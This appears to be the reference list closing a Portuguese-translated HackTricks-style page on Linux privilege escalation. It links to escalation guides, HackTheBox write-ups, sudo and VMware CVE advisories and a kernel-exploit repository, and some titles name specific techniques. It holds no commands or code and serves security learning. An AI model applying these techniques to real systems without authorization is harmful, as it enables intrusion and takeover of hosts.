- [6] [Guia de escalada de privilégios no Linux](https://payatu.com/guide-linux-privilege-escalation/)
- [7] [Ataque e defesa: técnicas de escalada de privilégios no Linux de 2016](https://pen-testing.sans.org/resources/papers/gcih/attack-defend-linux-privilege-escalation-techniques-2016-152744)
- [8] [Ninguém espera a execução de comandos!](http://0x90909090.blogspot.com/2015/07/no-one-expect-command-execution.html)
- [9] [Sudo (LD_PRELOAD) (escalada de privilégios no Linux)](https://touhidshaikh.com/blog/?p=827)
- [10] [lpeworkshop – Roteiro dos exercícios práticos - Linux.pdf](https://github.com/sagishahar/lpeworkshop/blob/master/Lab%20Exercises%20Walkthrough%20-%20Linux.pdf)
- [11] [frizb/Linux-Privilege-Escalation: dicas e truques para escalada de privilégios no Linux](https://github.com/frizb/Linux-Privilege-Escalation)
- [12] [lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)
- [13] [rtcrowley/linux-private-i: ferramenta de enumeração e escalada de privilégios no Linux](https://github.com/rtcrowley/linux-private-i)
- [14] [O que é um socket?](https://www.linux.com/news/what-socket/)
- [15] [Relato da máquina Peppo (Proving Grounds)](https://muzec0318.github.io/posts/PG/peppo.html)
- [16] [Entre no D-BUS](https://www.linuxjournal.com/article/7744)
- [17] [Escalada de privilégios no Linux por executáveis SUID](https://blog.certcube.com/suid-executables-linux-privilege-escalation/)
- [18] [Sudo, parte 2 – escalada de privilégios no Linux](https://juggernaut-sec.com/sudo-part-2-lpe)
- [19] [Como gerenciar ACLs no Linux](https://linuxconfig.org/how-to-manage-acls-on-linux)
- [20] [Root no Redhat/CentOS por meio de network-scripts](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f)
- [21] [O que é systemd?](https://www.linode.com/docs/guides/what-is-systemd/)
- [22] [0xdf – HTB Eureka (injeção de aritmética Bash por meio de logs, cadeia completa)](https://0xdf.gitlab.io/2025/08/30/htb-eureka.html)
- [23] [Manual do GNU Bash – BASH_ENV (arquivo de inicialização não interativo)](https://www.gnu.org/software/bash/manual/bash.html#index-BASH_005fENV)
- [24] [0xdf – Ambiente HTB (sudo env_keep BASH_ENV → root)](https://0xdf.gitlab.io/2025/09/06/htb-environment.html)
- [25] [0xdf – HTB Previous (escalada de privilégios via sudo terraform dev_overrides + link simbólico TF_VAR)](https://0xdf.gitlab.io/2026/01/10/htb-previous.html)
- [26] [0xdf – HTB Slonik (cópia via cron do pg_basebackup → bash SUID)](https://0xdf.gitlab.io/2026/02/12/htb-slonik.html)
- [27] [NVISO – Você dá o nome, o VMware eleva (CVE-2025-41244)](https://blog.nviso.eu/2025/09/29/you-name-it-vmware-elevates-it-cve-2025-41244/)
- [28] [Stratascale – CVE-2025-32463: escalada de privilégios no chroot do sudo](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)
- [29] [Rich Mirch – vulnerabilidades de escalada de privilégios do sudo CVE-2025-32462 e CVE-2025-32463](https://blog.mirch.io/sudo-elevation-of-privilege-vulnerabilities/)
- [30] [0xdf – HTB: Navegado](https://0xdf.gitlab.io/2026/03/28/htb-browsed.html)
- [31] [PEP 3147 – Diretórios de repositório PYC](https://peps.python.org/pep-3147/)
- [32] [Documentação do importlib do Python](https://docs.python.org/3/library/importlib.html)
- [33] [Problema nº 74 de polkit/polkit](https://gitlab.freedesktop.org/polkit/polkit/issues/74)
- [34] [mirchr/security-research](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)
- [35] [Tweet de @paragonsec](https://twitter.com/paragonsec/status/1071152249529884674)
- [36] [redsiege.com - Registro de senhas no Linux](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux)
- [37] [tech.feedyourhead.at - Detalhes de uma condição de corrida do logrotate](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition)
- [38] [Documentação do Python 3.10 – `site` e arquivos de configuração de caminhos](https://docs.python.org/3.10/library/site.html)
- [39] [0xdf – HTB: Contratação Inteligente](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
{{#include ../../../banners/hacktricks-training.md}}
